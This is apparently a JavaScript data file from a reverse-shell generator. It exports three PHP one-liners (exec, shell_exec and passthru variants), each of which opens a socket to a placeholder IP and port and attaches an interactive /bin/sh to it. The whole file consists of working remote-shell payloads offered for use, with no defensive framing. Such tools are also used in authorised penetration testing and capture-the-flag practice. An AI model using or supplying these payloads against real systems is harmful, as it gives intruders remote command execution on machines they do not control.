export const commands = {
  "PHP exec":                   'php -r \'$s=fsockopen("{IP}",{PORT});exec("/bin/sh -i <&3 >&3 2>&3");\'',
  "PHP shell_exec":             'php -r \'$s=fsockopen("{IP}",{PORT});shell_exec("/bin/sh -i <&3 >&3 2>&3");\'',
  "PHP passthru":               'php -r \'$s=fsockopen("{IP}",{PORT});passthru("/bin/sh -i <&3 >&3 2>&3");\'',
};
